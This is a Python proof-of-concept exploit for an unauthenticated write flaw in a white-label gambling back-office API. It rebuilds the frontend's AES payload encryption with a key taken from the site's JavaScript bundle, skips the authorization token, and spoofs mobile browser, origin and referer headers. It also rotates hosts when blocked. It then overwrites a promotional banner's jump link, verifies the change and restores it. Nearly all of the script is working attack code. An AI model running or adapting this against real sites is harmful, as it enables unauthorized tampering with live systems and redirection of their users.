#!/usr/bin/env python3
# 白标博彩后台 /admin-api/v1/activity/updateBanner 未授权写 PoC（读快照 → 写 → 前台回读 → 复原）
# 依赖: pip install cryptography   （仅用标准库 urllib，不依赖 requests）
# 注意：KEY 必须是【目标站自己的】前端 bundle 密钥；下列为脱敏占位。
#      全程不发 authorization_jwt；UA 用移动端 Safari；每次运行只做一条、跑完必复原。
import base64, json, os, sys
import urllib.request, urllib.error
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

KEY  = b"<AES_KEY_32B_FROM_BUNDLE>"          # 从 app.<hash>.js 字符串表取，32 字节
UA   = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 "
        "(KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1")
PARENT = "<PARENT_DOMAIN>"                    # 主域，如 example.com
HOSTS_ADMIN = ["https://h5." + PARENT, "https://admin." + PARENT]
HOSTS_READ  = ["https://h5." + PARENT, "https://www." + PARENT, "https://api." + PARENT]

READ  = "/active-api/v1/active/list"
WRITE = "/admin-api/v1/activity/updateBanner"

def enc(obj):
    iv = os.urandom(12)
    return base64.urlsafe_b64encode(
        iv + AESGCM(KEY).encrypt(iv, json.dumps(obj, separators=(",", ":")).encode(), None)
    ).decode().rstrip("=")

def dec(s):
    b = base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
    return json.loads(AESGCM(KEY).decrypt(b[:12], b[12:], None))

def call(hosts, path, body, bc):
    headers = {
        "Content-Type": "application/json",
        "business": "hg-admin", "source": "pc", "version": "1.0.0",
        "business_code": bc, "language": "zh-CN", "content_language": "zh-CN",
        "user-agent": UA,
    }
    payload = json.dumps({"aes_data": enc(body)}).encode()
    last = None
    for host in hosts:
        headers["origin"] = host
        headers["referer"] = host + "/"
        req = urllib.request.Request(host + path, data=payload, headers=headers, method="POST")
        try:
            r = urllib.request.urlopen(req, timeout=30)
            st, txt = r.status, r.read().decode()
        except urllib.error.HTTPError as e:
            st, txt = e.code, e.read().decode()
        except Exception as e:
            last = {"err": repr(e)}; continue
        out = {"host": host, "status": st}
        try:
            j = json.loads(txt)
            out["code"] = j.get("code"); out["message"] = j.get("message")
            d = j.get("data")
            if isinstance(d, dict) and "aes_data" in d:
                out["plain"] = dec(d["aes_data"])
        except Exception:
            out["raw"] = txt[:200]
        if st == 200:
            return out
        last = out      # 403/1010 时换下一个同源 Host 重试
    return last

def snapshot(bc):
    r = call(HOSTS_READ, READ, {"page": 1, "page_size": 50}, bc)
    assert r.get("code") == 200, r
    return r["plain"]

def main(bc, target_id, new_jump):
    snap = snapshot(bc)
    lst = snap.get("list") or snap.get("data") or []
    if isinstance(lst, dict):
        lst = lst.get("list", [])
    orig = next(x for x in lst if str(x.get("id")) == str(target_id))  # 全字段原值，用于复原
    print("[*] 原值:", json.dumps({k: orig.get(k) for k in ("id", "jump_path", "cover")}, ensure_ascii=False))

    body = dict(orig)
    body["jump_path"] = new_jump
    r = call(HOSTS_ADMIN, WRITE, body, bc)          # 关键：不带 authorization_jwt
    print("[*] 写:", r.get("status"), r.get("code"), r.get("message"))
    assert r.get("code") == 200, "写未成立: %r" % r

    r = call(HOSTS_READ, READ, {"id": target_id}, bc)
    lst = r.get("plain") or {}
    if isinstance(lst, dict):
        lst = lst.get("list", [])
    got = next((x for x in lst if str(x.get("id")) == str(target_id)), None)
    print("[*] 回读 jump_path =", (got or {}).get("jump_path"))
    assert got and got.get("jump_path") == new_jump, "回读未命中，改动可能未落库"

    # ---- 复原（必须执行）----
    r = call(HOSTS_ADMIN, WRITE, orig, bc)
    print("[*] 复原:", r.get("status"), r.get("code"))
    after = snapshot(bc)
    print("[*] 复原后全字段比对:", "OK(零差异)" if after == snap else "!! 有差异，人工检查")

if __name__ == "__main__":
    # python3 poc.py <business_code> <activity_id> <new_jump_path>
    main(sys.argv[1] if len(sys.argv) > 1 else "<TENANT_CODE>",
         sys.argv[2] if len(sys.argv) > 2 else "<ACTIVITY_ID>",
         sys.argv[3] if len(sys.argv) > 3 else "/probe-only")